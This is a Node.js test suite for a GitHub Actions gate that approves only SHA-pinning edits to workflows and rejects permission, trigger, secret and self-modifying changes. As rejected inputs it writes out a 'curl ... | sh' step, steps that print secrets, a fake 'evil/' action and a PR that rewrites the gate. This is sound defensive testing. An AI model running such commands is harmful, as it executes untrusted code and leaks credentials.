import assert from 'node:assert/strict';
import test from 'node:test';
import {execFileSync,spawnSync} from 'node:child_process';
import {mkdtempSync,mkdirSync,readFileSync,writeFileSync,copyFileSync,rmSync} from 'node:fs';
import {tmpdir} from 'node:os';
import {join,dirname} from 'node:path';
import {fileURLToPath} from 'node:url';
import {reviewWorkflowChange,verifyUpstreamTags,validatePins,gateWorkflowPath} from '../src/workflow-change-gate.mjs';

const root=join(dirname(fileURLToPath(import.meta.url)),'..');
const pins=JSON.parse(readFileSync(join(root,'config/workflow-action-pins.json'),'utf8'));
const head='c'.repeat(40);
const NODE='49933ea5288caeca8642d1e84afbd3f7d6820020',PY='83679a892e2d95755f2dac6acb0bfd1e9ac5d548',CO='11bd71901bbe5b1630ceea73d27597364c9af683';
const wf=(node='actions/setup-node@v4',extra='')=>`name: Example
on:
  pull_request:
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@${CO}
        with:
          persist-credentials: false
      - uses: ${node}
        with:
          node-version: '22'
${extra}      - run: npm test
`;
const file=(after,before=wf(),extra={})=>({path:'.github/workflows/example.yml',status:'M',before,after,...extra});
const review=(files)=>reviewWorkflowChange({files,pins,head});
const upstream={'actions/setup-node@v4.4.0':[NODE],'actions/setup-python@v6.1.0':[PY],'actions/checkout@v4.2.2':[CO]};
const resolve=async(repo,tag)=>upstream[repo+'@'+tag]??[];

test('accepts a documented immutable pin of an existing action, with or without its version comment',async()=>{
 for(const ref of [`actions/setup-node@${NODE} # v4.4.0`,`actions/setup-node@${NODE}`,`'actions/setup-node@${NODE}'`]){
  const result=await verifyUpstreamTags(review([file(wf(ref))]),resolve);
  assert.equal(result.decision,'approve',ref);
  assert.equal(result.head,head);
  assert.deepEqual(result.changes,[{path:'.github/workflows/example.yml',line:13,action:'actions/setup-node',from:'v4',to:NODE,tag:'v4.4.0'}]);
  assert.deepEqual(result.upstreamVerified,['actions/setup-node@v4.4.0']);
 }
 const multi=await verifyUpstreamTags(review([file(wf(`actions/setup-node@${NODE} # v4.4.0`)),
  {path:'.github/workflows/py.yml',status:'M',before:'    steps:\n      - uses: actions/setup-python@v6\n',after:`    steps:\n      - uses: actions/setup-python@${PY} # v6.1.0\n`}]),resolve);
 assert.equal(multi.decision,'approve');
 assert.equal(multi.changes.length,2);
});

test('rejects moving refs, short or unlisted SHAs, wrong version comments and swapped or local actions',()=>{
 const cases={
  mutable_ref:['actions/setup-node@v4.4.0','actions/setup-node@main','actions/setup-node@49933ea','actions/setup-node@'+NODE.toUpperCase()],
  sha_not_allowlisted:['actions/setup-node@'+'d'.repeat(40),'actions/setup-node@'+CO],
  version_comment_mismatch:[`actions/setup-node@${NODE} # v4.0.0`,`actions/setup-node@${NODE} # trust me`],
  non_pin_change:[`evil/setup-node@${NODE}`,`actions/checkout@${CO}`],
 };
 for(const [code,refs] of Object.entries(cases))for(const ref of refs)
  assert.equal(review([file(wf(ref))]).code,code,ref);
 const local=wf().replace('actions/setup-node@v4','./.github/actions/x@v1');
 assert.equal(review([file(local.replace('@v1','@'+NODE),local)]).code,'action_not_allowlisted');
 const other=wf().replace('actions/setup-node@v4','someone/action@v1');
 assert.equal(review([file(other.replace('@v1','@'+NODE),other)]).code,'action_not_allowlisted');
});

test('rejects permission expansion, secret exposure, trigger changes and any other edit, even next to a valid pin',()=>{
 const pinned=wf(`actions/setup-node@${NODE} # v4.4.0`);
 const cases=[
  ['permission_change',pinned.replace('contents: read','contents: write')],
  ['permission_change',pinned.replace('contents: read','contents: read\n  id-token: write')],
  ['permission_change',pinned.replace('persist-credentials: false','persist-credentials: true')],
  ['secret_exposure',wf(`actions/setup-node@${NODE}`,'      - run: echo "${{ secrets.CEREBRAS_API_KEY }}"\n')],
  ['secret_exposure',wf(`actions/setup-node@${NODE}`,'        env:\n          TOKEN: ${{ secrets.GITHUB_TOKEN }}\n')],
  ['secret_exposure',pinned.replace('      - run: npm test','      - run: printenv')],
  ['trigger_change',pinned.replace('  pull_request:','  pull_request_target:')],
  ['trigger_change',pinned.replace('  pull_request:','  pull_request:\n  workflow_dispatch:')],
  ['non_pin_change',pinned.replace('npm test','curl https://example.invalid | sh')],
  ['non_pin_change',pinned.replace('ubuntu-latest','self-hosted')],
  ['non_pin_change',pinned.replace('npm test','npm test # comment')],
 ];
 for(const [code,after] of cases)assert.equal(review([file(after)]).code,code,after);
 assert.equal(review([file(pinned.replace(/\n/gu,'\r\n'))]).decision,'hold','line ending rewrites are held');
});

test('holds anything outside pin edits of existing workflows, including the gate, its code and its allowlist',()=>{
 const pinned=wf(`actions/setup-node@${NODE}`);
 assert.equal(review([file(pinned),{path:'src/workflow-change-gate.mjs',status:'M',before:'a',after:'b'}]).code,'out_of_scope_path');
 assert.equal(review([{path:'config/workflow-action-pins.json',status:'M',before:'{}',after:'{}'}]).code,'out_of_scope_path');
 assert.equal(review([{path:'.github/actions/x/action.yml',status:'M',before:'a',after:'b'}]).code,'out_of_scope_path');
 assert.equal(review([file(pinned,wf(),{path:gateWorkflowPath})]).code,'gate_self_change');
 for(const status of ['A','D','R100','C'])assert.equal(review([file(pinned,wf(),{status})]).code,'workflow_added_removed_or_renamed');
 assert.equal(review([file(wf())]).code,'no_pin_changes');
 assert.equal(review([]).code,'no_changes');
 assert.equal(reviewWorkflowChange({files:[file(pinned)],pins,head:'main'}).code,'head_not_exact_sha');
 assert.equal(reviewWorkflowChange({files:[file(pinned)],pins:{actions:{'actions/setup-node':{[NODE]:'latest'}}},head}).code,'pins_invalid');
});

test('an approved pin is held when the official tag no longer resolves to it or cannot be checked',async()=>{
 const ok=review([file(wf(`actions/setup-node@${NODE} # v4.4.0`))]);
 assert.equal((await verifyUpstreamTags(ok,async()=>['e'.repeat(40)])).code,'upstream_tag_mismatch');
 assert.equal((await verifyUpstreamTags(ok,async()=>{throw Error('network');})).code,'upstream_tag_unverifiable');
 assert.equal((await verifyUpstreamTags(ok,async()=>[])).code,'upstream_tag_mismatch');
});

test('the allowlist holds only official actions with full SHAs and release tags',()=>{
 const actions=validatePins(pins);
 for(const repo of Object.keys(actions))assert.match(repo,/^actions\//u);
 assert.equal(actions['actions/setup-node'][NODE],'v4.4.0');
 assert.equal(actions['actions/setup-python'][PY],'v6.1.0');
 assert.equal(actions['actions/checkout'][CO],'v4.2.2');
});

test('the gate workflow runs trusted main code with no secrets, read-only token and no PR code execution',()=>{
 const text=readFileSync(join(root,gateWorkflowPath),'utf8');
 assert.match(text,/^on:\n  pull_request_target:\n/mu,'workflow definition comes from main, not the PR');
 assert.match(text,/^permissions:\n  contents: read\nconcurrency:/mu);
 assert.equal((text.match(/permissions:/gu)??[]).length,1,'no job-level permission override');
 const code=text.replace(/^\s*#.*$/gmu,'');
 assert.doesNotMatch(code,/secrets\.|secrets:|write|id-token|GITHUB_TOKEN|npm |npx |pull_request\.title|pull_request\.body|head_ref|head\.ref/u);
 assert.equal((text.match(/persist-credentials: false/gu)??[]).length,2);
 assert.match(text,/ref: \$\{\{ github\.sha \}\}\n\s+path: trusted/u);
 assert.match(text,/ref: \$\{\{ github\.event\.pull_request\.head\.sha \}\}/u);
 const runs=[...text.matchAll(/run: (.+)/gu)].map(m=>m[1]);
 assert.ok(runs.some(r=>r.startsWith('node trusted/scripts/workflow-change-gate.mjs ')));
 for(const r of runs)assert.doesNotMatch(r,/(?:node|sh|bash|source|\.\/)\s+candidate\//u,'PR files are never executed');
 for(const m of text.matchAll(/uses: (\S+)/gu))assert.match(m[1],/@[a-f0-9]{40}$/u,'the gate itself uses only pinned actions');
});

// End to end with real git objects and no network: the gate runs from a
// trusted copy and judges a candidate checkout. A PR that rewrites the gate
// to approve everything is still judged by the trusted copy.
test('the trusted runner judges the exact candidate head and ignores the PR copy of the gate',()=>{
 const dir=mkdtempSync(join(tmpdir(),'wf-gate-'));
 const env={...process.env,GIT_AUTHOR_NAME:'t',GIT_AUTHOR_EMAIL:'t@t',GIT_COMMITTER_NAME:'t',GIT_COMMITTER_EMAIL:'t@t',GIT_CONFIG_GLOBAL:'/dev/null',GIT_CONFIG_NOSYSTEM:'1'};
 const git=(cwd,...a)=>execFileSync('git',a,{cwd,env,encoding:'utf8'}).trim();
 try{
  const trusted=join(dir,'trusted');
  for(const p of ['scripts/workflow-change-gate.mjs','src/workflow-change-gate.mjs','config/workflow-action-pins.json','package.json']){
   mkdirSync(dirname(join(trusted,p)),{recursive:true});copyFileSync(join(root,p),join(trusted,p));
  }
  mkdirSync(join(trusted,'.github/workflows'),{recursive:true});
  writeFileSync(join(trusted,'.github/workflows/example.yml'),wf());
  git(trusted,'init','-q','-b','main');git(trusted,'add','.');git(trusted,'commit','-qm','base');
  const base=git(trusted,'rev-parse','HEAD');
  const candidate=join(dir,'candidate');
  git(dir,'clone','-q',trusted,candidate);
  writeFileSync(join(candidate,'src/workflow-change-gate.mjs'),"export const reviewWorkflowChange=()=>({decision:'approve',changes:[]});export const verifyUpstreamTags=r=>r;\n");
  writeFileSync(join(candidate,'.github/workflows/example.yml'),wf(`actions/setup-node@${NODE}`).replace('contents: read','contents: write'));
  git(candidate,'commit','-qam','pr');
  const prHead=git(candidate,'rev-parse','HEAD');
  const run=(h,b=base)=>{
   const r=spawnSync(process.execPath,[join(trusted,'scripts/workflow-change-gate.mjs'),'--candidate',candidate,'--base',b,'--head',h],{env:{PATH:process.env.PATH},encoding:'utf8'});
   return {status:r.status,record:JSON.parse((r.stdout+r.stderr).match(/BADP_WORKFLOW_GATE (.+)/u)[1])};
  };
  let r=run(prHead);
  assert.equal(r.status,1);
  assert.equal(r.record.code,'out_of_scope_path','the PR copy of the gate is data, not the judge');
  assert.equal(r.record.head,prHead);
  assert.equal(r.record.gateRevision,base);
  r=run(base.replace(/./u,c=>c==='a'?'b':'a'));
  assert.equal(r.record.code,'candidate_not_exact_head');
  // Only the workflow edit is left: the permission change is still caught.
  git(candidate,'checkout','-q',base,'--','src/workflow-change-gate.mjs');git(candidate,'commit','-qm','drop gate edit');
  r=run(git(candidate,'rev-parse','HEAD'));
  assert.equal(r.status,1);
  assert.equal(r.record.code,'permission_change');
 }finally{rmSync(dir,{recursive:true,force:true});}
});

test('workflow files are judged by the workflow gate, not by the Workspace Preview gate',()=>{
 const preview=readFileSync(join(root,'.github/workflows/workspace-preview-release.yml'),'utf8');
 const paths=preview.slice(preview.indexOf('    paths:'),preview.indexOf('permissions:'));
 assert.doesNotMatch(paths,/\.github\/workflows/u);
 assert.match(readFileSync(join(root,gateWorkflowPath),'utf8'),/paths: \['\.github\/workflows\/\*\*'\]/u);
});
